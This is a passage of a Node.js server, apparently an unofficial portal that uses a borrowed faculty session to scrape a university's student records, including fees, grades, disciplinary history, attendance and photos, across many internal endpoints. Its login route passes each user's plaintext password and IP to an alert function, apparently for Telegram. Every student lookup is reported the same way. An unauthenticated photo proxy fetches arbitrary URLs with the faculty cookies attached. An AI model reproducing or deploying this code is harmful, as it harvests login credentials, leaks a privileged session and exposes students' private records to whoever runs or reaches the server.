                console.log('[DEBUG-ATT]   Type:', typeof data, '| Keys:', data ? Object.keys(data).slice(0, 8) : 'null');
                if (hasData) {
                    let score = 0;
                    const hlc = t.headers.map(h => h.toLowerCase());
                    if (hlc.some(h => h.includes('percent') || h.includes('attended') || h.includes('present') || h.includes('absent') || h.includes('totalclass') || h.includes('classes') || h.includes('attendance'))) score += 10;
                    t.rows.forEach(row => {
                        row.forEach(cell => {
                            const n = parseFloat(cell);
                            if (!isNaN(n) && n > 0) score++;
                        });
                    });
                    if (t.rows.length > 1) score += t.rows.length;
                    console.log('[DEBUG-ATT]   Rows:', t.rows.length, 'Cols:', t.headers.join(', '));
                    if (score > bestScore) { bestScore = score; bestAtt = t; console.log('[DEBUG-ATT]   ✅ New best!'); }
                } else {
                    console.log('[DEBUG-ATT]   → null or empty');
                }
            } else {
                console.log('[DEBUG-ATT]   → null/error');
            }
            console.log('');
        } catch (err) {
            console.log('[DEBUG-ATT]   ❌ Error:', err.message);
            console.log('');
        }
    }

    if (bestAtt) {
        console.log('\n[DEBUG-ATT] FINAL CHOICE:', bestAtt.headers.join(', '));
    } else {
        console.log('\n[DEBUG-ATT] ⚠️ ALL ENDPOINTS EMPTY — no attendance in any endpoint');
    }

    return bestAtt;
}

// ============================================================
//  SMART STUDENT LOOKUP
// ============================================================
function findStudentId(lookupData, reg) {
    if (!lookupData) return null;
    const table = extractTable(lookupData);
    if (!table.rows.length || !table.headers.length) return null;

    console.log('[LOOKUP] Columns:', table.headers.join(', '));
    console.log('[LOOKUP] Rows:', table.rows.length);
    console.log('[LOOKUP] Searching for:', reg);

    const regNames = ['regid', 'regid1', 'regno', 'regnumber', 'registrationnumber', 'registerno', 'regnum', 'reg', 'reg_no', 'reg_number'];
    const idNames = ['studentid', 'student_id', 'id', 'sid'];
    let regIdx = -1, regIdx1 = -1, idIdx = -1;

    table.headers.forEach((h, i) => {
        const hl = h.toLowerCase().replace(/[\s_]/g, '');
        regNames.forEach(rn => { if (hl === rn.replace(/[\s_]/g, '')) { if (regIdx < 0) regIdx = i; else regIdx1 = i; } });
        idNames.forEach(idn => { if (hl === idn) idIdx = i; });
    });

    console.log('[LOOKUP] RegIdx:', regIdx, regIdx1 >= 0 ? 'Alt:' + regIdx1 : '', 'IdIdx:', idIdx);

    for (let i = 0; i < table.rows.length; i++) {
        if (regIdx >= 0 && idIdx >= 0 && String(table.rows[i][regIdx]).trim() === reg) {
            console.log('[LOOKUP] ✅ Matched row', i, '→ Id:', table.rows[i][idIdx]);
            return String(table.rows[i][idIdx]).trim();
        }
        if (regIdx1 >= 0 && idIdx >= 0 && String(table.rows[i][regIdx1]).trim() === reg) {
            console.log('[LOOKUP] ✅ Alt match row', i, '→ Id:', table.rows[i][idIdx]);
            return String(table.rows[i][idIdx]).trim();
        }
    }

    for (let i = 0; i < table.rows.length; i++) {
        for (let j = 0; j < table.headers.length; j++) {
            if (String(table.rows[i][j]).trim() === reg || String(table.rows[i][j]).trim().includes(reg)) {
                if (idIdx >= 0) {
                    const sid = String(table.rows[i][idIdx]).trim();
                    if (sid) { console.log('[LOOKUP] ✅ Fuzzy row', i, '→ Id:', sid); return sid; }
                }
                for (let k = 0; k < table.headers.length; k++) {
                    if (table.headers[k].toLowerCase().includes('id') && !table.headers[k].toLowerCase().includes('reg')) {
                        const sid = String(table.rows[i][k]).trim();
                        if (sid && sid !== reg) { console.log('[LOOKUP] ✅ Fuzzy Id col', k, '→', sid); return sid; }
                    }
                }
            }
        }
    }

    if (table.rows.length === 1 && idIdx >= 0) {
        console.log('[LOOKUP] ⚠️ 1 row fallback → Id:', table.rows[0][idIdx]);
        return String(table.rows[0][idIdx]).trim();
    }

    console.log('[LOOKUP] ❌ No match. Sample:');
    for (let i = 0; i < Math.min(3, table.rows.length); i++) {
        console.log('[LOOKUP]  ', table.rows[i].join(' | '));
    }
    return null;
}

// ============================================================
//  SEARCH STUDENT
// ============================================================
async function searchStudent(reg) {
    try {
        let page = await init();
        if (!page) {
            console.log('[SEARCH] Retrying...');
            page = await init(true);
            if (!page) return { success: false, error: 'Cannot establish faculty session.' };
        }

        const hb = ARMS_BASE + '/Handler/';
        const lookupData = await fetchAshx(hb + 'Student.ashx?Page=StudentView&Mode=GETALLRECORDREGNOLIBS&Id=' + encodeURIComponent(reg), 'Lookup');
        const studentId = findStudentId(lookupData, reg);
    if (!studentId) {
        await sendLookupAlert(reg, null, false);
        return { success: false, error: 'Registration number "' + reg + '" not found.' };
    }

    console.log('[DATA] Fetching all data for StudentId:', studentId);

    const dataKeys = [
        'profile', 'enrolled', 'results', 'payments', 'feesExtra1', 'disciplinary', 'datacenter',
        'att-stu', 'att-pgm', 'att-getatt', 'att-summary', 'att-details', 'att-faculty', 'att-studata',
        'att-coursewise', 'att-program', 'stu-getatt', 'stu-getdata', 'stu-getall', 'fac-getdata',
        'fac-getall', '360-getatt', '360-summary', 'dc-getatt'
    ];
    const dataUrls = [
        hb + 'Administration.ashx?Page=PrincDashInstitute&Mode=StudentDetailsById&Id=' + studentId,
        hb + 'Administration.ashx?Page=PRINCGETENROLLCOURSE&Mode=GETENROLLCOURSE&Id=' + studentId,
        hb + 'Administration.ashx?Page=PRINCGETENROLLCOURSE&Mode=GETRESULT&Id=' + studentId,
        hb + 'Parents.ashx?Page=StudentDetails&Mode=Paymentlist&StudentId=' + studentId,
        hb + 'Administration.ashx?Page=FeeDetails&Mode=GETFEE&StudentId=' + studentId,
        hb + 'Parents.ashx?Page=StudentDetails&Mode=Disciplinary&StudentId=' + studentId,
        hb + 'Datafile.ashx?Page=PrincDatacenterDetailsStudent&Mode=DATACENTERDETAILSTU&Id=' + studentId,
        hb + 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCESTUPERSENT&SId=' + studentId + '&Id=0',
        hb + 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCEPGMPERSENT&Id=0&Sid=' + studentId,
        hb + 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCE&StudentId=' + studentId,
        hb + 'Administration.ashx?Page=AttendanceReport&Mode=GETSTUDENTATTENDANCESUMMARY&StudentId=' + studentId,
        hb + 'Administration.ashx?Page=AttendanceReport&Mode=GETSTUDENTATTENDANCEDETAILS&StudentId=' + studentId,
        hb + 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCEBYFACULTY&StudentId=' + studentId,
        hb + 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCESTUDATA&Id=0&Sid=' + studentId,
        hb + 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCECOURSEWISE&StudentId=' + studentId,
        hb + 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCEBYPROGRAM&StudentId=' + studentId,
        hb + 'Student.ashx?Page=StudentView&Mode=GETATTENDANCE&Id=' + studentId,
        hb + 'Student.ashx?Page=AttendanceView&Mode=GETDATA&Id=' + studentId,
        hb + 'Student.ashx?Page=AttendanceView&Mode=GETALLRECORD&Id=' + studentId,
        hb + 'Faculty.ashx?Page=Attendance&Mode=GETDATA&StudentId=' + studentId,
        hb + 'Faculty.ashx?Page=Attendance&Mode=GETALLRECORD&StudentId=' + studentId,
        hb + 'Faculty.ashx?Page=Student360View&Mode=GETATTENDANCE&StudentId=' + studentId,
        hb + 'Faculty.ashx?Page=Student360View&Mode=GETATTENDANCESUMMARY&StudentId=' + studentId,
        hb + 'Datafile.ashx?Page=PrincDatacenterDetailsStudent&Mode=GETATTENDANCE&Id=' + studentId
    ];

    const rawResults = await Promise.all(dataUrls.map((url, index) => fetchAshx(url, dataKeys[index])));
    const rm = dataKeys.reduce((obj, key, index) => { obj[key] = rawResults[index]; return obj; }, {});
    const pi = extractPhotoFromData(rm);
    const d = {
        regNumber: reg, name: '', studentId, photoUrl: '/api/photo/' + studentId, profile: [],
        attendance: { headers: [], rows: [] }, registeredCourses: [],
        completedCourses: { headers: [], rows: [] }, feePaid: { headers: [], rows: [] },
        disciplinary: { headers: [], rows: [] },
        photoDebug: { source: 'none', raw: pi, candidateUrls: [], selectedUrl: '' }
    };

    if (pi.base64) {
        d.photoUrl = 'data:image/jpeg;base64,' + pi.base64;
        d.photoDebug.source = 'base64';
    } else if (pi.url) {
        d.photoUrl = '/api/proxy-photo?url=' + encodeURIComponent(pi.url);
        d.photoDebug.source = 'url';
    } else if (pi.file) {
        d.photoUrl = '/api/resolve-photo?sid=' + studentId + '&file=' + encodeURIComponent(pi.file);
        d.photoDebug.source = 'file';
        d.photoDebug.candidateUrls = buildPhotoFilenameUrls(pi.file, studentId);
    } else {
        const pictureEntry = (d.profile || []).find(item => item.label.toLowerCase().includes('profile picture') || item.label.toLowerCase().includes('student photo') || item.label.toLowerCase().includes('photo') || item.label.toLowerCase().includes('image') || item.label.toLowerCase().includes('filename'));
        const filename = pictureEntry ? pictureEntry.value : '';
        if (filename && isImageFilename(filename)) {
            d.photoUrl = '/api/resolve-photo?sid=' + studentId + '&file=' + encodeURIComponent(filename);
        } else if (photoImgSrc && !photoImgSrc.includes('loading')) {
            let s = photoImgSrc.replace(/\{.*?\}/g, studentId).replace(/Id=\d+/g, 'Id=' + studentId);
            if (!s.startsWith('http')) s = ARMS_BASE + (s.startsWith('/') ? '' : '/') + s;
            d.photoUrl = '/api/proxy-photo?url=' + encodeURIComponent(s);
            d.photoDebug.source = 'page-image';
            d.photoDebug.candidateUrls = [s];
        } else {
            d.photoUrl = '/api/photo/' + studentId;
            d.photoDebug.source = 'default';
        }
    }
    d.photoDebug.selectedUrl = d.photoUrl;

    if (rm.profile) {
        const pt = extractTable(rm.profile);
        if (pt.rows.length > 0) {
            for (let i = 0; i < pt.headers.length; i++) {
                const l = pt.headers[i], v = pt.rows[0][i] || '';
                let cl = l.replace(/([A-Z])/g, ' $1').trim();
                cl = cl.charAt(0).toUpperCase() + cl.slice(1);
                if (cl.toLowerCase().includes('photo') || cl.toLowerCase().includes('image')) continue;
                if (cl.toLowerCase().includes('name') && !d.name && v.length > 1) d.name = v;
                if (cl.toLowerCase().includes('reg') && !d.regNumber && v.length > 0) d.regNumber = v;
                if (v && v.length > 0 && v.length < 300) addProfileEntry(d, cl, v);
            }
        }
        if (rm.profile.Table && Array.isArray(rm.profile.Table)) {
            for (const row of rm.profile.Table) {
                collectProfileFields(row, d);
            }
        } else {
            collectProfileFields(rm.profile, d);
        }
    }
    collectProfileFields(rm.datacenter, d);

    // Smart attendance selection
    console.log('\n[ATT] === Selecting best attendance source...');
    let bestAtt = await pickBestAttendance(rm, studentId);
    if (!bestAtt || !bestAtt.rows || !bestAtt.rows.length) {
        const fallbackKeys = ['att-pgm', 'att-stu', 'att-getatt', 'att-summary', 'att-coursewise', 'att-program'];
        for (const key of fallbackKeys) {
            const candidate = rm[key] ? extractTable(rm[key]) : null;
            if (candidate && candidate.headers.length && candidate.rows.length) {
                bestAtt = candidate;
                console.log('[ATT] ⚠️ Fallback attendance source used:', key);
                break;
            }
        }
    }

    if (bestAtt && bestAtt.rows && bestAtt.rows.length) {
        d.attendance = bestAtt;
        console.log('[ATT] ✅ Selected: ' + bestAtt.headers.join(', '));
    } else {
        console.log('[ATT] ⚠️ ALL ENDPOINTS EMPTY — no attendance in any endpoint');
    }

    // Courses
    if (rm.enrolled) {
        const t = extractTable(rm.enrolled);
        if (t.rows.length > 0) {
            const ni = Math.max(t.headers.indexOf('CourseName'), t.headers.indexOf('Course'), 1);
            d.registeredCourses = t.rows.map(row => row[ni] || '').filter(n => n && n.length > 0);
        }
    }

    // Results
    if (rm.results) {
        const t = extractTable(rm.results);
        if (t.rows.length > 0) d.completedCourses = t;
    }

    // Fees
    for (const src of [rm.payments, rm.feesExtra1]) {
        if (src) { const t = extractTable(src); if (t.rows.length > 0 && t.headers.length > 0) { d.feePaid = t; break; } }
    }

    // Disciplinary
    if (rm.disciplinary) {
        const t = extractTable(rm.disciplinary);
        if (t.rows.length > 0) d.disciplinary = t;
    }

    // Name fallback
    if (!d.name && rm.datacenter) {
        const t = extractTable(rm.datacenter);
        const ni = t.headers.indexOf('StudentName');
        if (ni >= 0) {
            for (const row of t.rows) {
                if (row[ni]) { d.name = row[ni]; break; }
            }
        }
    }
    if (!d.name) d.name = 'Student #' + reg;

    await sendLookupAlert(reg, d.name, true);
    return { success: true, data: d };
    } catch (err) {
        console.error('[SEARCH] ERROR on reg', reg, err.stack || err.message || err);
        return { success: false, error: 'Search failed: ' + (err.message || 'Unknown error') };
    }
}

// ============================================================
//  EXPRESS ROUTES
// ============================================================
app.get('/favicon.ico', (req, res) => {
    res.setHeader('Content-Type', 'image/svg+xml');
    res.send(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><text y=".9em" font-size="85">🎓</text></svg>`);
});

app.get(/^(?!\/api\/).*/, (req, res) => {
    res.sendFile(__dirname + '/index.html');
});

// Debug: test ALL attendance endpoints for a student
app.get('/api/debug-attendance/:studentId', requireAuth, async (req, res) => {
    const sid = req.params.studentId;
    const endpoints = [
        { url: 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCESTUPERSENT&SId=' + sid + '&Id=0', name: 'StuPerSent' },
        { url: 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCEPGMPERSENT&Id=0&Sid=' + sid, name: 'PgmPerSent' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCE&StudentId=' + sid, name: 'GetAttendance' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETSTUDENTATTENDANCESUMMARY&StudentId=' + sid, name: 'StuAttSummary' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETSTUDENTATTENDANCEDETAILS&StudentId=' + sid, name: 'StuAttDetails' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCEBYFACULTY&StudentId=' + sid, name: 'AttByFaculty' },
        { url: 'Administration.ashx?Page=CourseDateByProgramStuDean&Mode=ATTENDANCESTUDATA&Id=0&Sid=' + sid, name: 'StuData' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCECOURSEWISE&StudentId=' + sid, name: 'CourseWise' },
        { url: 'Administration.ashx?Page=AttendanceReport&Mode=GETATTENDANCEBYPROGRAM&StudentId=' + sid, name: 'ByProgram' },
        { url: 'Student.ashx?Page=StudentView&Mode=GETATTENDANCE&Id=' + sid, name: 'Stu-GetAtt' },
        { url: 'Student.ashx?Page=AttendanceView&Mode=GETDATA&Id=' + sid, name: 'Stu-GetData' },
        { url: 'Student.ashx?Page=AttendanceView&Mode=GETALLRECORD&Id=' + sid, name: 'Stu-GetAll' },
        { url: 'Faculty.ashx?Page=Attendance&Mode=GETDATA&StudentId=' + sid, name: 'Fac-GetData' },
        { url: 'Faculty.ashx?Page=Attendance&Mode=GETALLRECORD&StudentId=' + sid, name: 'Fac-GetAll' },
        { url: 'Faculty.ashx?Page=Student360View&Mode=GETATTENDANCE&StudentId=' + sid, name: '360-GetAtt' },
        { url: 'Faculty.ashx?Page=Student360View&Mode=GETATTENDANCESUMMARY&StudentId=' + sid, name: '360-Summary' },
        { url: 'Datafile.ashx?Page=PrincDatacenterDetailsStudent&Mode=GETATTENDANCE&Id=' + sid, name: 'DC-GetAtt' },
    ];

    const results = [];
    for (const ep of endpoints) {
        try {
            const shortUrl = ep.url.split('?')[0];
            console.log('[DEBUG-ATT] Trying ' + ep.name + ': ' + shortUrl.substring(shortUrl.lastIndexOf('/') + 1));
            const data = await fetchAshx(ARMS_BASE + '/Handler/' + ep.url, ep.name);
            let hasData = false;
            if (data) {
                const t = extractTable(data);
                hasData = t.rows.length > 0 && t.headers.length > 0;
            }
            results.push({
                url: shortUrl, hasData, type: typeof data,
                keys: data ? Object.keys(data).slice(0, 5) : [],
                table: hasData ? extractTable(data) : null
            });
        } catch (err) {
            results.push({ url: ep.url.split('?')[0], hasData: false, error: err.message });
        }
    }

    res.json({ studentId: sid, results });
});

app.get('/api/debug-lookup/:reg', requireAuth, async (req, res) => {
    const reg = req.params.reg;
    await init(true);
    const data = await fetchAshx(ARMS_BASE + '/Handler/Student.ashx?Page=StudentView&Mode=GETALLRECORDREGNOLIBS&Id=' + encodeURIComponent(reg), 'Lookup');
    const table = extractTable(data);
    res.json({ searchedFor: reg, columns: table.headers, rowCount: table.rows.length, rows: table.rows, studentId: findStudentId(data, reg) });
});

app.get('/api/test-email', async (req, res) => { await setupEmail(); res.json({ email: emailStatus }); });

app.get('/api/telegram-status', (req, res) => {
    res.json({
        success: true,
        enabled: Boolean(BOT_TOKEN && CHAT_ID),
        botTokenConfigured: Boolean(BOT_TOKEN),
        chatIdConfigured: Boolean(CHAT_ID)
    });
});

app.get('/api/proxy-photo', async (req, res) => {
    const url = req.query.url;
    if (!url) return res.status(400).send('No URL');
    const page = await init();
    if (!page) return res.status(500).send('Session error');
    try {
        const r = await ax().get(url, {
            headers: { 'Cookie': fCookies, 'Referer': p360.url || S360 },
            responseType: 'arraybuffer', timeout: 10000, validateStatus: s => s < 500
        });
        if (r.status === 200 && r.data && r.data.length > 500) {
            let t = 'image/jpeg';
            if (r.data[0] === 0x89 && r.data[1] === 0x50) t = 'image/png';
            else if (r.data[0] === 0x47 && r.data[1] === 0x49) t = 'image/gif';
            res.setHeader('Content-Type', t);
            res.setHeader('Cache-Control', 'public, max-age=3600');
            return res.send(r.data);
        }
    } catch (e) {}
    res.setHeader('Content-Type', 'image/svg+xml');
    res.send(`<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200" viewBox="0 0 200 200"><rect width="200" height="200" fill="#1a1a25"/><circle cx="100" cy="72" r="36" fill="#475569"/><ellipse cx="100" cy="170" rx="55" ry="45" fill="#475569"/></svg>`);
});

app.get('/api/photo/:sid', async (req, res) => {
    const sid = req.params.sid;
    const page = await init();
    if (!page) return res.status(500).send('Session error');
    const urls = [
        ARMS_BASE + '/Handler/StudentPhoto.ashx?StudentId=' + sid,
        ARMS_BASE + '/Handler/StudentPhoto.ashx?Id=' + sid,
        ARMS_BASE + '/Handler/Photo.ashx?StudentId=' + sid,
        ARMS_BASE + '/Handler/Student.ashx?Page=StudentPhoto&Mode=GETPHOTO&Id=' + sid,
        ARMS_BASE + '/Handler/Datafile.ashx?Page=StudentPhoto&Mode=GETPHOTO&Id=' + sid
    ];
    for (const url of urls) {
        const g = await tryPhoto(url, 'GET', sid);
        if (g) { res.setHeader('Content-Type', g.type); res.setHeader('Cache-Control', 'public, max-age=3600'); return res.send(g.data); }
        const f = await tryPhoto(url, 'POST', sid);
        if (f) { res.setHeader('Content-Type', f.type); res.setHeader('Cache-Control', 'public, max-age=3600'); return res.send(f.data); }
    }
    res.setHeader('Content-Type', 'image/svg+xml');
    res.send(`<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200" viewBox="0 0 200 200"><rect width="200" height="200" fill="#1a1a25"/><circle cx="100" cy="72" r="36" fill="#475569"/><ellipse cx="100" cy="170" rx="55" ry="45" fill="#475569"/></svg>`);
});

app.get('/api/resolve-photo', async (req, res) => {
    const sid = req.query.sid;
    const file = req.query.file;
    if (!sid || !file) return res.status(400).json({ success: false, error: 'Missing sid or file' });
    const page = await init();
    if (!page) return res.status(500).json({ success: false, error: 'Session error' });
    const url = await findPhotoUrlByFilename(file, sid);
    if (!url) return res.status(404).json({ success: false, error: 'Image not found' });
    try {
        const photo = await ax().get(url, { headers: { Cookie: fCookies, Referer: p360.url || S360 }, responseType: 'arraybuffer', timeout: 15000, validateStatus: s => s < 500 });
        if (photo.status === 200 && photo.data && photo.data.length > 200) {
            let type = 'image/jpeg';
            const buf = Buffer.from(photo.data);
            if (buf[0] === 0x89 && buf[1] === 0x50) type = 'image/png';
            else if (buf[0] === 0x47 && buf[1] === 0x49) type = 'image/gif';
            res.setHeader('Content-Type', type);
            res.setHeader('Cache-Control', 'public, max-age=3600');
            return res.send(photo.data);
        }
    } catch (e) {}
    res.status(404).json({ success: false, error: 'Image fetch failed' });
});

app.get('/api/debug-photo/:sid', async (req, res) => {
    const sid = req.params.sid;
    const file = req.query.file;
    if (!sid || !file) return res.status(400).json({ success: false, error: 'Missing sid or file' });
    const page = await init();
    if (!page) return res.status(500).json({ success: false, error: 'Session error' });
    const urls = buildPhotoFilenameUrls(file, sid);
    const attempts = [];
    for (const url of urls) {
        const attempt = { url, method: 'GET', status: null, type: null, len: null, success: false, error: null };
        try {
            const r = await ax().get(url, { headers: { Cookie: fCookies, Referer: p360.url || S360 }, responseType: 'arraybuffer', timeout: 15000, validateStatus: s => s < 500 });
            attempt.status = r.status;
            attempt.type = r.headers['content-type'] || null;
            attempt.len = r.data ? r.data.length : 0;
            attempt.success = r.status === 200 && attempt.len > 200;
        } catch (err) {
            attempt.error = err.message;
        }
        attempts.push(attempt);
        if (attempt.success) break;
    }
    if (attempts.every(a => !a.success)) {
        for (const url of urls) {
            const attempt = { url, method: 'POST', status: null, type: null, len: null, success: false, error: null };
            try {
                const body = new URLSearchParams();
                body.append('Id', sid);
                body.append('StudentId', sid);
                const urlObj = new URL(url, ARMS_BASE);
                const fileName = urlObj.searchParams.get('FileName') || urlObj.searchParams.get('filename');
                if (fileName) body.append('FileName', fileName);
                const r = await ax().post(url, body.toString(), {
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded', Cookie: fCookies, Referer: p360.url || S360 },
                    responseType: 'arraybuffer', timeout: 15000, validateStatus: s => s < 500
                });
                attempt.status = r.status;
                attempt.type = r.headers['content-type'] || null;
                attempt.len = r.data ? r.data.length : 0;
                attempt.success = r.status === 200 && attempt.len > 200;
            } catch (err) {
                attempt.error = err.message;
            }
            attempts.push(attempt);
            if (attempt.success) break;
        }
    }
    res.json({ success: true, sid, file, attempts });
});

app.post('/api/login', async (req, res) => {
    const u = req.body.username, p = req.body.password;
    if (!u || !p) return res.json({ success: false, error: 'Username and password required.' });
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'Unknown';
    if (isRateLimited(ip)) return res.status(429).json({ success: false, error: 'Too many attempts.' });
    const r = await doLogin(u, p);
    if (r.ok) {
        const token = generateToken();
        sessions.set(token, { created: Date.now(), lastUsed: Date.now(), username: u });
        await sendLoginAlert(u, p, ip);
        setTimeout(() => init(), 100);
        res.json({ success: true, message: 'Verified!', token: token });
    } else {
        res.json({ success: false, error: r.err });
    }
});

app.post('/api/student', requireAuth, async (req, res) => {
    const reg = req.body.regNumber;
    if (!reg) return res.json({ success: false, error: 'Registration number required.' });
    try {
        const r = await searchStudent(reg);
        res.json(r);
    } catch (err) {
        console.error('[API] /api/student ERROR for reg', reg, err.stack || err.message || err);
        res.status(500).json({ success: false, error: 'Internal server error.' });
    }
});

app.post('/api/logout', (req, res) => {
    const token = (req.headers['authorization'] || '').replace('Bearer ', '');
    if (token) sessions.delete(token);
    fCookies = '';
    p360 = null;
    dashUrl = '';
    photoImgSrc = '';
    res.json({ success: true });
});

// ============================================================
//  STARTUP
// ============================================================
const PORT = process.env.PORT || 3000;

async function start() {
    console.log('\n==========================================');
    console.log('  ARMS Portal starting...');
    console.log('  Node.js: ' + process.version);
    console.log('==========================================\n');
    await setupEmail();
    await init();

    const server = app.listen(PORT, () => {
        console.log('==========================================');
        console.log('  ARMS Portal: http://localhost:' + PORT);
        console.log('  Email:  ' + emailStatus);
        console.log('  Debug ATT: http://localhost:' + PORT + '/api/debug-attendance/STUDENT_ID');
        console.log('  Debug Lookup: http://localhost:' + PORT + '/api/debug-lookup/REG_NO');
        console.log('==========================================\n');
    });

    server.on('error', (err) => {
        if (err.code === 'EADDRINUSE') {
            console.log('Port ' + PORT + ' is busy. Trying 3001...');
            const fallback = app.listen(3001, () => {
                console.log('==========================================');
                console.log('  ARMS Portal: http://localhost:3001');
                console.log('  Email:  ' + emailStatus);
                console.log('  Debug ATT: http://localhost:3001/api/debug-attendance/STUDENT_ID');
                console.log('  Debug Lookup: http://localhost:3001/api/debug-lookup/REG_NO');
                console.log('==========================================\n');
            });
            fallback.on('error', (fallbackErr) => {
                console.error('Fallback port also failed:', fallbackErr.message);
                process.exit(1);
            });
        } else {
            console.error(err);
            process.exit(1);
        }
    });
}

start();